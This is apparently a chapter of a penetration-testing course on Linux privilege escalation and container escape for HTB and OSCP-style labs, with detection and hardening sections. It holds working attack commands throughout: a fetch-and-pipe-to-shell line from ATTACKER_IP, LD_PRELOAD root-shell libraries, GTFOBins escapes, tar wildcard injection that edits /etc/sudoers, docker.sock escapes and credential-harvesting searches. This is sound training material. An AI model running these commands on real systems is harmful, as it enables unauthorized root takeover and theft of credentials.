---
title: "Linux Privilege Escalation & Container Escape Basics"
description: "Complete Linux local privilege escalation playbook: manual & automated enumeration (LinPEAS, pspy64), sudo/LD_PRELOAD/GTFOBins, SUID/PATH/SO hijacking, capabilities, cron wildcards, internal services, kernel exploits, and Docker/LXD escapes."
chapter: 6
phase: "Privilege Escalation"
difficulty: "intermediate"
order: 6
tags: ["linux", "privesc", "suid", "sudo", "capabilities", "cron", "docker"]
relatedLinks:
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
  - label: "Reactor — Easy Linux Notes"
    href: "/labs/reactor/"
---

## Mental Model

Linux privilege escalation identifies **where a `uid=0` (`root`) context executes, reads, or trusts user-controlled input**—a binary, script, environment variable, shared library search path, capability, cron wildcard, container socket, or localhost-only service (such as JupyterLab and internal root APIs in [DevHub](/labs/devhub/)).

---

## 1. Systematic Manual & Automated Enumeration

```bash
# Identity, groups, OS & kernel
id; whoami; groups
uname -a; cat /etc/os-release

# Sudo rights & listening internal-only services
sudo -l 2>/dev/null
ss -lntp                                  # Check 127.0.0.1 / ::1 admin ports!
ps auxf                                   # Check cmdline args for leaked tokens/passwords

# SUID/SGID binaries & Linux file capabilities
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null

# Scheduled tasks, writable dirs & environment variables
cat /etc/crontab; ls -la /etc/cron.*
systemctl list-timers --all 2>/dev/null
ls -la /home /opt /var/www /var/backups
env
```

### Automated Survey Tools

```bash
# LinPEAS (highlights writable services, CVEs, secrets, caps, Docker sockets)
curl -fsSL http://<ATTACKER_IP>:8000/linpeas.sh | sh
./linpeas.sh -a | tee /tmp/linpeas.out

# pspy64 (observes short-lived root cron jobs & scripts WITHOUT requiring root)
./pspy64 -pf -i 1000

# Kernel exploit correlation
./linux-exploit-suggester.sh
```

---

## 2. Sudo Abuse, `LD_PRELOAD` & GTFOBins

Always inspect `sudo -l` output carefully—including `env_keep`, `NOPASSWD`, wildcard patterns (`*`), and allowed arguments.

### `LD_PRELOAD` Shared Library Hijacking

If `sudo -l` reports **`env_keep+=LD_PRELOAD`**, the dynamic linker loads your `.so` into the root process *before* `main()` executes:

```c
// /tmp/shell.c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0, 0, 0);
    system("/bin/bash -p");
}
```

```bash
gcc -fPIC -shared -o /tmp/shell.so /tmp/shell.c -nostartfiles
sudo LD_PRELOAD=/tmp/shell.so <ALLOWED_CMD>
```

### Common GTFOBins Escapes

```bash
sudo find . -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo vim -c ':!/bin/sh'
sudo less /etc/profile         # inside less: !/bin/sh
sudo python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

---

## 3. SUID / SGID Binaries, `PATH` & Shared Library Hijacking

When a binary carries the **`SUID` bit (`-rwsr-xr-x`)**, the kernel executes it with the **owner's effective UID (`euid=0`)**.

```bash
# PATH hijacking (if custom SUID calls e.g. system("service apache2 restart"))
echo -e '#!/bin/bash\n/bin/bash -p' > /tmp/service && chmod +x /tmp/service
export PATH=/tmp:$PATH
/usr/local/bin/custom-suid

# Inspect missing shared libraries or writable RPATH/RUNPATH
ldd /usr/local/bin/custom-suid
readelf -d /usr/local/bin/custom-suid | grep -E 'RPATH|RUNPATH'
```

If a shared library is missing or loads from a writable directory, compile a malicious `.so` with `__attribute__((constructor))` executing `setresuid(0,0,0); system("/bin/bash -p");`.

---

## 4. Linux File Capabilities (`getcap`)

Capabilities split monolithic `root` power into granular flags stored in extended file attributes (`security.capability`). Certain capabilities grant immediate root:

| Capability | Escape Command |
|---|---|
| **`cap_setuid+ep`** (`python3`/`perl`/`node`) | `python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'` |
| **`cap_dac_read_search+ep`** (`tar`) | `tar czf /tmp/s.tgz /etc/shadow && tar xzf /tmp/s.tgz -C /tmp` |
| **`cap_dac_override+ep`** | Append root user to `/etc/passwd` or grant `ALL` in `/etc/sudoers` |

---

## 5. Cron Jobs & Wildcard Injection

Inspect `/etc/crontab`, `/etc/cron.d/*`, `/var/spool/cron/crontabs/*`, and `systemctl list-timers`.

- **Writable script:** append `chmod +s /bin/bash` or a reverse shell.
- **Tar wildcard injection:** if root runs `tar czf /backup/out.tar.gz *` inside a user-writable directory, filenames starting with `--` are parsed as **`tar` CLI options**:

```bash
echo -e '#!/bin/bash\nchmod +s /bin/bash' > shell.sh && chmod +x shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
# Wait for cron -> execute: /bin/bash -p
```

---

## 6. Internal Services, Writable `/etc/passwd` & NFS

- **Localhost APIs & secrets:** Check `ss -lntp` and `/proc/<PID>/cmdline`. Root-owned Flask/Jupyter/MCP/Redis services bound to `127.0.0.1` frequently trust local callers.
- **Writable `/etc/passwd`:**

```bash
openssl passwd -6 'Pass123!'
# Append line: r00t:<HASH>:0:0:root:/root:/bin/bash
su r00t
```

- **NFS `no_root_squash`:** Mount from attacker host as `root`, copy `/bin/bash`, run `chmod +s`, then execute `/path/bash -p` locally as a standard user.

---

## 7. Group-Based & Container Escapes (`docker`, `lxd`)

If `id` includes **`docker`**, **`lxd`**, or **`disk`**, host takeover is immediate:

```bash
# docker group -> mount host root filesystem inside privileged container
docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh

# Writable /var/run/docker.sock from inside a container
curl --unix-socket /var/run/docker.sock -X POST -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["chroot","/host","/bin/sh"],"Binds":["/:/host"]}' \
  http://localhost/containers/create
```

> **Warning:** Verify exact kernel and glibc versions before attempting kernel exploits (DirtyPipe `CVE-2022-0847`, PwnKit `CVE-2021-4034`, Baron Samedit `CVE-2021-3156`)—failed exploits can panic the host.

---

## 8. Mechanics, Limits & Defensive Telemetry

### Unix Permission, SUID, and Capability Mechanics
Linux access checks are not just a single UID comparison: a process has real, effective, and saved UIDs/GIDs plus supplementary groups, and file execution can change effective credentials through the SUID/SGID bits. The kernel honors SUID on scripts only in limited/ignored ways (Linux ignores SUID on scripts; interpreters may read them), so SUID escalation targets are usually ELF binaries or misconfigured wrappers. Scripts executed by a privileged process can still escalate via writable interpreter paths, arguments, environment, or imported modules.

- **SUID binaries:** GTFOBins catalogs binaries that can spawn a shell or execute commands under their effective UID. A SUID binary that drops privileges, sanitizes `PATH`, or uses absolute paths is harder to abuse; versions and build options matter.
- **Capabilities:** file capabilities are stored in `security.capability` and grant specific kernel capabilities to a program. Capabilities like `cap_setuid+ep` let a process change its UID to 0 (subject to capability semantics and UID mappings); `cap_dac_override+ep` bypasses file DAC checks; `cap_dac_read_search+ep` bypasses read/search. Capability-bearing interpreters are especially dangerous; check `getcap -r /` and inspect whether the binary drops capabilities before running user code.
- **`sudo`:** `sudo -l` shows the invoking user's rules, including `env_keep` and `SETENV` behavior, command wildcards, and `NOPASSWD`. A wildcard like `/bin/cat *` may allow reading arbitrary files, while `sudoedit` with writable editor/file paths or GTFOBins commands can spawn shells. Modern sudo has `use_pty`, timestamp records, and policy plugins; `sudo -l` output alone may omit environment restrictions or require a password.
- **`LD_PRELOAD`/`LD_LIBRARY_PATH`:** the dynamic linker ignores privileged-environment variables (`LD_PRELOAD`, `LD_LIBRARY_PATH`) when executing SUID/SGID binaries or set-capability binaries for security; the classic `LD_PRELOAD` attack applies when a privileged `sudo` command preserves the variable via `env_keep` or when the target runs without elevated privilege. The `_init`/constructor runs when the library is loaded.
- **Library search and `RPATH`/`RUNPATH`:** `ldd` can run the loader and is not safe on untrusted binaries; `readelf -d` is safer for inspection. `$ORIGIN` RPATH, missing libraries, and writable library directories can create hijack opportunities. `LD_AUDIT` is another linker mechanism restricted for privileged binaries.
- **`/etc/passwd` and NFS:** `/etc/passwd` is usually world-readable but root-writable; writable `/etc/passwd` lets you add a UID 0 account (using the appropriate crypt hash). NFS `no_root_squash` trust depends on export options and `AUTH_SYS` UID mapping; showmount reveals exports but not necessarily full option lists.

### Cron, Wildcards, and Race/Environment Issues
Cron/timer jobs run with the job owner's credentials, often root, and may have a minimal `PATH` and environment. Writable scripts or files in directories used by root jobs are direct escalation paths. Wildcard injection works because shells expand `*` into filenames that start with `-`, which the target utility may parse as options (`tar --checkpoint-action`, `rsync -e`, `zip -T --unzip-command`, etc.); the exact flag varies by utility and version. `pspy` observes `/proc` process creation polling without root if procfs allows it; it can miss very short-lived processes or be blocked by hidepid/namespace restrictions. Kernel exploits such as the named CVEs require matching vulnerable versions and can crash containers/hosts; check kernel build and distro backports before use.

### Containers and Group Escapes
Membership in `docker` or access to a writable `docker.sock` is effectively root on the host (the Docker daemon runs as root and can mount host paths or start privileged containers). `lxd` membership can allow privileged container creation depending on configuration and image availability. Other group memberships (`disk`, `shadow`, `sudo`) have direct or indirect impact. Container escapes exploit namespace/capability/volume misconfigurations or kernel vulnerabilities; being root inside a container is not root on the host by itself, but the blast radius depends on capabilities, seccomp, AppArmor/SELinux, user namespaces, mounted sockets, and host-path volumes. Do not assume an escape works without checking those boundaries.

### Detection & Telemetry
Linux auditd (`execve`, `setuid`/`setresuid`, file watches on `/etc/passwd`, `/etc/sudoers`, `/etc/cron*`, `/etc/ld.so.preload`), `sysmon-for-linux`/eBPF process telemetry, systemd journal, shell history, and `sudo` logs provide visibility. High-value sequences include a web/service account spawning a shell, unusual `sudo` argument patterns, SUID binary execution with suspicious environment/args, writes to privileged config files, new cron jobs, and container processes spawning outside expected cgroups. Recall that auditd configurations and log integrity need protection; attackers with root can stop auditing, so remote log shipping and integrity monitoring matter.

### Operational Limits
Automated enumerators are noisy and sometimes outdated; GTFOBins payloads depend on binary flags and version. Avoid destructive tests (e.g., modifying `/etc/passwd` or overwriting system binaries) unless explicitly authorized and reversible; prefer copying to a test path or showing read-only proof. Record exact commands and roll back changes during cleanup.

---

## 9. Detection, Hardening & Exam Checklist

**Detection & Hardening:**
- Deploy `auditd` rules monitoring `execve` with `euid=0` from service accounts and writes to `/etc/passwd`, `/etc/sudoers`, and `/etc/cron*`.
- Avoid passing secrets on command lines (world-readable via `/proc/<PID>/cmdline`).
- Never assign `docker`/`lxd` groups to untrusted users; enforce `root_squash` on NFS and explicit absolute paths + `NOEXEC` in `sudoers`.
- Run services with least privilege and no shell; enable SELinux/AppArmor; patch kernel/libc; restrict writable service/config files and use `use_pty`/logging in sudo.

**HTB / THM / OSCP Exam Checklist:**
1. Run `sudo -l`, `id`, `ss -lntp`, and `ps auxf` first.
2. Check SUID/SGID and `getcap -r / 2>/dev/null` against GTFOBins.
3. Run `pspy64` for 2–3 minutes to catch short-lived root cron jobs.
4. Hunt `/opt`, `/var/www`, `/var/backups`, and home dirs for `.db`, `.env`, `.git`, SSH keys, and backups.
5. Check `docker`/`lxd`/`disk` groups and `/var/run/docker.sock`.
6. Use kernel exploits only after configuration and credential paths are exhausted.

---

## 10. Enumeration Deep Dive & Tool Flags

### Comprehensive Manual Survey

```bash
# Identity, groups, UID, sudoer rules, SELinux/AppArmor
id; whoami; groups; lastlog | head; w; last -a | head
sudo -l
sudo -V
cat /etc/os-release; uname -a; cat /proc/version; hostnamectl 2>/dev/null
lsb_release -a 2>/dev/null; arch; getconf LONG_BIT

# Kernel, patches, package versions, running services
uname -r; dpkg -l 2>/dev/null | head -30 || rpm -qa | head -30
systemctl list-units --type=service --state=running 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null | head -40
systemctl list-timers --all 2>/dev/null
service --status-all 2>/dev/null
ps auxwwf

# Security modules and kernel features
cat /sys/kernel/security/lsm 2>/dev/null
getenforce 2>/dev/null; sestatus 2>/dev/null
aa-status 2>/dev/null
sysctl kernel.unprivileged_userns_clone 2>/dev/null
sysctl kernel.yama.ptrace_scope 2>/dev/null
ls -l /proc/sys/kernel/core_pattern 2>/dev/null; cat /proc/sys/kernel/core_pattern 2>/dev/null

# Users, password hashes, sudoers, PAM
cat /etc/passwd
cat /etc/group
sudo cat /etc/shadow 2>/dev/null || cat /etc/shadow 2>/dev/null
cat /etc/sudoers 2>/dev/null
ls -la /etc/sudoers.d/ 2>/dev/null; cat /etc/sudoers.d/* 2>/dev/null
cat /etc/pam.d/common-auth 2>/dev/null; ls -la /etc/pam.d/

# Network, sockets, routes, mounts, filesystems
ip addr; ip route; ss -tulpn; netstat -tulpn 2>/dev/null
cat /etc/hosts; cat /etc/resolv.conf
mount; df -hT; cat /proc/mounts
findmnt -R / 2>/dev/null | head -50
cat /etc/fstab 2>/dev/null

# Cron, systemd units, timers, at jobs
crontab -l 2>/dev/null
ls -la /etc/cron.d /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly 2>/dev/null
cat /etc/crontab 2>/dev/null
systemctl list-unit-files --type=service --type=timer 2>/dev/null
ls -la /etc/systemd/system /lib/systemd/system 2>/dev/null
atq 2>/dev/null; ls -la /var/spool/at 2>/dev/null
```

### Writable Files, SUID, Capabilities, Suspicious Binaries

```bash
# SUID/SGID binaries and capabilities
find / -xdev -perm -4000 -type f -ls 2>/dev/null
find / -xdev -perm -2000 -type f -ls 2>/dev/null
getcap -r / 2>/dev/null
capsh --print 2>/dev/null

# Interesting writable locations (exclude noisy proc/sys)
find / -xdev \( -path /proc -o -path /sys -o -path /dev \) -prune -o -writable -type d -print 2>/dev/null | head -100
find / -xdev -writable -type f 2>/dev/null | grep -Ev '^/(proc|sys|dev|tmp|var/tmp)' | head -100

# Files owned by root but writable by current user (misconfigurations)
find / -xdev -type f -user root -writable 2>/dev/null | head -80
find / -xdev -type d \( -perm -0002 -o -perm -0020 \) 2>/dev/null | head -80

# Custom/non-package binaries, scripts, backups, credentials
find / -xdev -type f \( -name '*.bak' -o -name '*.old' -o -name '*.zip' -o -name '*.tar*' -o -name '*.sql' -o -name '*.kdbx' \) 2>/dev/null
ls -la /opt /srv /var/www /usr/local/bin /home 2>/dev/null
```

### Automated Enumeration Tools & Safe Usage

| Tool | Command / Use | Notes |
|---|---|---|
| **LinPEAS** | `./linpeas.sh -a` (all checks), `-s` (stealth/no ANSI), `-q` quiet | Fast triage; findings require manual verification; EDR may flag it |
| **LinEnum** | `./LinEnum.sh -s -k keyword -r report` | Classic shell enumeration |
| **unix-privesc-check** | `./unix-privesc-check standard` / `detailed` | Broad but noisy |
| **linux-exploit-suggester** | `./linux-exploit-suggester.sh` | Maps kernel to candidate exploits; verify patches |
| **pspy** | `./pspy64 -pf -i 1000` (`-p` processes, `-f` file events, `-i` interval ms) | Monitors short-lived root cron jobs without root; inspect flags with `--help` |
| **deepce** | `./deepce.sh` | Docker container enumeration/escape checks (authorized lab) |
| **GTFOBins** | `https://gtfobins.github.io/` | Lookup binary → SUID/sudo/capability abuse |
| **searchsploit** | `searchsploit linux kernel 5.15` | Local exploit DB; validate exact build/backports |
| **kube-hunter / kube-bench / peirates** | See Kubernetes section | Cluster/kubelet/RBAC posture testing |

```bash
# Example: run linpeas with output saved, then grep for key signals
chmod +x linpeas.sh
./linpeas.sh -s -q 2>/dev/null | tee linpeas.out | grep -Ei 'SUID|capability|sudo|password|writable|cron|docker|lxd|root' | head -100
```

---

## 11. Sudo & Capability Exploitation Cookbook

### Sudo Rules, GTFOBins and Environment Attacks

`sudo -l` output must be read carefully: exact command arguments, `NOPASSWD`, `SETENV`, `env_keep`, `sudoedit`, wildcards, and whether the command can spawn a shell or editor.

```bash
sudo -l
# If allowed to run a binary such as vim, python, find, awk, less, tar, etc. without password:
sudo vim -c ':!/bin/sh'              # may or may not keep privileges; test in lab
sudo python3 -c 'import os; os.system("/bin/sh")'
sudo find / -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo less /etc/hosts                 # then inside pager: !sh
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
sudo env /bin/sh
sudo tee /etc/sudoers.d/pwned <<< 'user ALL=(ALL) NOPASSWD:ALL'   # if tee is allowed with root write
```

**Editor/pager/wildcard/argument risks:** if sudo permits `vim`, `nano`, `less`, `man`, `zip`, `tar`, `rsync`, `git`, `find`, `chmod`, `cp`, `tee`, `xargs`, `python`, `perl`, `ruby`, `node`, `php`, `apt`, `pip`, `npm`, etc., consult GTFOBins for the exact version behavior. With `sudoedit` and `EDITOR`, the editor runs as the invoking user on a temporary file; sometimes a symlink or file ownership manipulation can read/write privileged files—test only in lab.

**Environment-based rules:**

- `env_keep+=LD_PRELOAD`: compile a shared library with a constructor that spawns a shell, allow sudo to load it, then run any allowed sudo command. The library runs as root before the target binary drops/uses privileges.
- `env_keep+=PYTHONPATH`, `PERL5OPT`, `BASH_ENV`, `ENV`, `RUBYOPT`, `NODE_OPTIONS`, `LD_LIBRARY_PATH`: inject code/config into an allowed interpreter if not sanitized.
- `SETENV` / `env_reset` misconfigurations: `sudo -E` or inline `VAR=...` if policy allows.
- `sudo -u` transitions to another local user can expose that user's keys/configs; not always root but may pivot.

```bash
# Example malicious LD_PRELOAD library for an authorized lab
cat <<'EOF' > /tmp/shell.c
#include <stdio.h>
#include <unistd.h>
__attribute__((constructor)) void init() { setuid(0); setgid(0); system("/bin/sh"); }
EOF
gcc -shared -fPIC -o /tmp/shell.so /tmp/shell.c
sudo LD_PRELOAD=/tmp/shell.so <allowed-command>
```

**Sudo CVEs:** **CVE-2021-3156 (Baron Samedit)** is a heap-based buffer overflow in sudo's argument parsing affecting multiple older sudo versions. **CVE-2021-4034 (PwnKit)** is a local privilege escalation in `pkexec` (polkit) present in many Linux distributions. Check package versions and patch status; use only known public PoCs in an isolated lab, and never assume a vulnerable banner without verifying.

```bash
# Version and vulnerability candidates (correlate against distro advisories)
sudo --version | head -2
dpkg -l | grep -E 'sudo|policykit|pkexec|polkit' 2>/dev/null || rpm -qa | grep -E 'sudo|polkit'
```

### Linux Capabilities

Capabilities split root privileges into independent units. `cap_setuid+ep` means effective+permitted setuid capability; if a binary or interpreter has it, it can change UID to root.

```bash
getcap -r / 2>/dev/null
capsh --print
# Show capabilities of a specific binary
getcap /usr/bin/python3.11
```

| Capability | Abuse Example (authorized lab) |
|---|---|
| `cap_setuid+ep` | `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'` or `perl -e 'use POSIX; POSIX::setuid(0); exec "/bin/sh";'` |
| `cap_setgid+ep` | Change GID to a privileged group, read group-protected files |
| `cap_dac_read_search+ep` | Read arbitrary files, e.g., `tar -cf /tmp/shadow.tar /etc/shadow` or `base64 /etc/shadow` via capable binary |
| `cap_dac_override+ep` | Bypass file read/write permission checks (e.g., `cp`/`tee` to root files) |
| `cap_sys_admin+ep` | Mount filesystems, e.g., mount a crafted filesystem over `/etc` or use FUSE/mount namespaces |
| `cap_sys_ptrace+ep` | Attach to root processes and inject/read memory (`gdb -p <pid>`, process injection) |
| `cap_net_raw+ep` | Packet capture/spoofing (`tcpdump`), ARP/DNS spoofing on local segment (authorized only) |
| `cap_net_admin+ep` | Modify interfaces/routes/firewall, network namespaces |
| `cap_sys_module+ep` | Load kernel modules (`insmod`) if module signature policy permits |
| `cap_chown+ep` | Change ownership of files; can chain with SUID/configs |
| `cap_fowner+ep` | Change file ownership/permissions (`chmod`/`chown`) |
| `cap_sys_chroot+ep` | Chroot escapes/chroot manipulation in some contexts |
| `cap_syslog+ep` | Read kernel logs/dmesg |
| `cap_mknod+ep` | Create device nodes; combined with other access can be dangerous |

Capabilities on interpreters are especially dangerous because arbitrary code runs with those capabilities. Monitor file capability changes (`setcap`), audit with `getcap -r /`, and avoid giving capabilities to general-purpose tools. `no_new_privs` and restricted user namespaces reduce kernel attack surface.

---

## 12. SUID/SGID, Shared Libraries & Binary Analysis

```bash
# Identify SUID/SGID binaries and inspect them
find / -xdev -perm -4000 -type f 2>/dev/null
find / -xdev -perm -2000 -type f 2>/dev/null
ls -l /path/to/suid-binary
file /path/to/suid-binary
strings -a /path/to/suid-binary | grep -Ei 'system|exec|popen|/bin/sh|HOME|PATH|config'
ldd /path/to/suid-binary
readelf -d /path/to/suid-binary | grep -Ei 'RPATH|RUNPATH|NEEDED'
checksec --file=/path/to/suid-binary 2>/dev/null
```

### GTFOBins-Style Examples

```bash
# SUID bash (if bash itself is SUID)
bash -p

# SUID find
find . -exec /bin/sh -p \; -quit

# SUID python / perl / ruby
python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
perl -e 'exec "/bin/sh";'
ruby -e 'exec "/bin/sh"'

# SUID vim (when built with python support)
vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-p")'

# SUID tar checkpoint action
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh

# SUID env
env /bin/sh -p

# SUID cp (if cp inherits root and can set SUID on output; verify config)
cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash && /tmp/rootbash -p

# SUID nmap (legacy builds with interactive mode)
nmap --interactive   # then: !sh
```

**Caveats:** many binaries drop privileges (`setuid(getuid())`, `PR_SET_NO_NEW_PRIVS`, AppArmor/SELinux profiles) and GTFOBins marks which environment/arguments are required (`sudo`, `SUID`, `capabilities`). Distribution patches and compile options change behavior. Verify locally, don't assume every list entry works.

### Shared Library Hijacking & RPATH

- If an SUID/sudo-executed binary loads a library from a writable directory or honors `LD_LIBRARY_PATH`/`LD_PRELOAD` (often stripped from secure-execution contexts but sometimes via wrapper scripts), a malicious `.so` can execute as the privileged user.
- Inspect `ldd` output and `readelf -d` for `RPATH`/`RUNPATH`; check whether the binary searches relative to current directory or a writable directory.
- Compile a malicious library against exported symbol names (`nm -D` on the target library) so the loader accepts it, or use `LD_AUDIT`/`LD_DEBUG` in lab to understand loader behavior.
- `patchelf --set-rpath` can analyze/patch binaries for lab testing. Secure fixes: compile with `-Wl,-z,origin` and absolute trusted paths, strip `LD_*` env vars, set `no_new_privs`, and avoid writable library paths.

---

## 13. Cron, Systemd, Logrotate & Wildcard Injection

### Cron and Systemd Timer Discovery

```bash
# What runs as root?
cat /etc/crontab /etc/cron.d/* 2>/dev/null
ls -la /var/spool/cron/crontabs /var/spool/cron 2>/dev/null
cat /var/spool/cron/crontabs/* 2>/dev/null
ls -la /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly
systemctl list-timers --all
systemctl cat <unit>
systemctl status <unit>

# Watch processes/files without root (pspy)
./pspy64 -pf -i 1000
```

**Cron PATH hijacking:** if a root cron script calls a command without absolute path (e.g., `tar`, `backup.sh`), and `/etc/crontab` defines a PATH including writable directories or the current directory, placing a malicious executable earlier in PATH can execute as root. Check `/etc/crontab` `PATH=`, user crontab env, and script contents.

**Writable script/config:** if `/etc/cron.daily/backup.sh` or `/etc/cron.d/backup` is writable by your user (or a group you belong to), append a command and wait for cron.

**Wildcard injection (tar/rsync/chown/chmod/zip):**

```bash
# Example: root cron runs `tar -cf /tmp/backup.tar *` inside a directory you can write.
# In the directory, create checkpoint options as filenames:
echo 'echo "root ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers' > shell.sh
printf '' > '--checkpoint=1'
printf '' > '--checkpoint-action=exec=sh shell.sh'
# With tar >= 1.30, the checkpoint action executes shell.sh as root when cron runs.
# Clean up files and restore /etc/sudoers after lab proof.
```

Similar wildcard tricks apply to `chown`/`chmod` (`--reference=...` and `--shared`?), `rsync` (`-e` options via filename? rsync wildcard injection historically `--rsh`? Check version), `zip` (`--unzip-command`?), `7z`, and `tar` `--to-command`. Always inspect the exact command line and version; avoid destructive options.

**Systemd unit/timer abuse:** if a root-owned service file or its `ExecStart=` script is writable, modify/restart it; if you can create units in a root-searched path (unlikely without misconfig), `systemctl daemon-reload`. Check `systemctl cat`, `systemd-analyze security`, `ls -la /etc/systemd/system`, and drop-ins in `/etc/systemd/system/<unit>.service.d/`.

**Logrotate abuse:** if root runs `logrotate` and a logrotate config or target log directory is writable, use `create`/`postrotate` or symlink tricks (old versions/with `su` disabled) to run commands or write files as root. Verify version/config and scope carefully.

**`at` / `anacron` / `batch`:** queued jobs may execute later; `atq`/`at -l` lists them. Check `/var/spool/at` permissions.

---

## 14. Kernel Exploit Workflow & CVE Reference

Kernel exploits are **last-resort, version-sensitive** and can crash or corrupt the target. Workflow:

1. Collect kernel + distribution build: `uname -a`, `/etc/os-release`, package versions, architecture, containerization, LSM (`getenforce`, `aa-status`).
2. Run `linux-exploit-suggester.sh` or `searchsploit linux kernel <version>` offline; correlate with distro security advisories (backports mean a low mainline version may still contain fixes).
3. Look for the **least risky** viable exploit. Verify architecture, kernel config options, and required userspace tools (`gcc`, headers, `musl-gcc`).
4. Clone a lab VM with identical kernel/distro, snapshot, compile, and test. Read the exploit source before running; avoid destructive payloads.
5. Explain detection/noise and cleanup; kernel exploitation often leaves crash logs, suspicious binaries, or system instability.

```bash
uname -a
cat /etc/os-release
./linux-exploit-suggester.sh 2>/dev/null | head -80
searchsploit "Linux Kernel" | head -30
# Cross-compile static if needed (example)
gcc -static -O2 -o exploit exploit.c
# or with musl
musl-gcc -static -O2 -o exploit exploit.c
```

**Frequently referenced Linux LPEs (all patch-verified only):**

| CVE | Component | Notes |
|---|---|---|
| CVE-2016-5195 | Dirty COW (kernel COW race) | Old kernels; public PoCs exist; verify patch/version |
| CVE-2021-3156 | Sudo (“Baron Samedit”) | Heap overflow in sudo; requires vulnerable sudo build |
| CVE-2021-4034 | Polkit `pkexec` (“PwnKit”) | SUID `pkexec` present and vulnerable; widely patched |
| CVE-2021-3493 | OverlayFS (Ubuntu-specific) | Kernel/user-namespace dependent |
| CVE-2022-0847 | Dirty Pipe | Kernel 5.8+ vulnerable range; fixed in 5.16.11/5.15.25/5.10.102 |
| CVE-2022-2588 | cls_route net/sched | Requires user namespaces; verify config |
| CVE-2023-0386 | OverlayFS | Requires unprivileged user namespaces; patched kernels safe |

None of these should be tried just because a kernel version looks old; validate exact patch status first.

---

## 15. Credential Hunting on Linux

```bash
# Shell histories and user configs
cat ~/.bash_history ~/.zsh_history 2>/dev/null
find /home /root -maxdepth 3 -type f \( -name '*history*' -o -name '*.env' -o -name '.netrc' -o -name '.pgpass' -o -name '.my.cnf' -o -name '.git-credentials' \) -ls 2>/dev/null

# SSH/GPG/cloud/Kubernetes/Docker credentials
find / -xdev -type f \( -name 'id_rsa' -o -name 'id_ed25519' -o -name '*.pem' -o -name '*.key' -o -name 'known_hosts' -o -name 'authorized_keys' \) 2>/dev/null
ls -la ~/.ssh ~/.aws ~/.azure ~/.kube ~/.docker ~/.config/gcloud 2>/dev/null
cat ~/.aws/credentials 2>/dev/null; cat ~/.kube/config 2>/dev/null; cat ~/.docker/config.json 2>/dev/null

# Environment and process command lines (may reveal secrets)
env
cat /proc/1/environ 2>/dev/null | tr '\0' '\n'
for p in /proc/[0-9]*/environ; do tr '\0' '\n' < "$p" 2>/dev/null | grep -Ei 'PASS|TOKEN|KEY|SECRET|DB|API'; done

# Application/config/log/database credentials
grep -RIl --exclude-dir=proc --exclude-dir=sys --exclude-dir=dev -E 'password|passwd|secret|api[_-]?key|token' /var/www /opt /srv /etc 2>/dev/null | head -80
ls -la /var/backups /var/lib/mysql /var/lib/postgresql 2>/dev/null
```

**High-yield targets:** `.git` repos (`git log -p`, `.git/config` remotes with embedded credentials), `wp-config.php`, `.env`, Docker Compose files, Kubernetes secrets mounted as files (`/var/run/secrets/kubernetes.io/serviceaccount/token`), CI runner tokens, backup archives, `/var/log` authentication logs, SQLite databases, `ssh-agent` sockets, and process memory/writable `/proc`.

```bash
# Git repository review
find / -xdev -type d -name .git 2>/dev/null
git -C /path/to/repo log --all --oneline --decorate -20
git -C /path/to/repo grep -nEi 'password|token|secret|api[_-]?key'

# Secrets scanning in authorized scope
trufflehog filesystem /path/to/scope --json
gitleaks detect --source /path/to/repo --report-format json --report-path leaks.json
```

---

## 16. Container & Kubernetes Escalation Paths

Already covered earlier: `docker` group / writable `docker.sock` gives host root via bind mount; `lxd` group can create a privileged container mounting `/`. Additional checks:

```bash
# Are we in a container? Inspect cgroups, namespaces, env, mounts
cat /proc/1/cgroup; ls -la /.dockerenv /run/.containerenv 2>/dev/null
cat /proc/self/status | grep -E 'Cap|Seccomp|NoNewPrivs'
mount | head -40
env | grep -Ei 'KUBERNETES|DOCKER|HOSTNAME'

# Kubernetes service account token and API access
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null)
APISERVER="https://kubernetes.default.svc"
curl -sk -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/namespaces/$NS/pods"
kubectl auth can-i --list 2>/dev/null
kubectl get pods,secrets,serviceaccounts -n "$NS" 2>/dev/null
```

Kubernetes privilege escalation often uses RBAC permissions such as `create pods`, `get secrets`, `impersonate`, `escalate`, `bind`, or `create rolebindings`. A pod with a mounted `hostPath` or `privileged: true` can mount the host filesystem or use `nsenter` to escape. Kubelet API (`10250`) with anonymous auth or stolen client certs can execute commands via `/run`/`/exec` depending on config. Tools: `peirates`, `deepce`, `kube-hunter` (external cluster), `kube-bench` (CIS benchmark), `kubectl-who-can`, `rbac-police`. Always confirm cluster ownership and scope before running tools against Kubernetes APIs.

```bash
# Node escape from privileged pod (authorized lab only)
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
# Mount host root via hostPath in a pod spec (requires permission)
```

**Defenses:** don't mount Docker socket into containers; avoid privileged containers and `hostPath`; use non-root users, read-only root filesystems, seccomp/AppArmor, Pod Security Admission; restrict RBAC least privilege; rotate service-account tokens; audit `kubectl`/API server logs and suspicious execs.

---

## 17. Linux PrivEsc Lab & Reporting Checklist

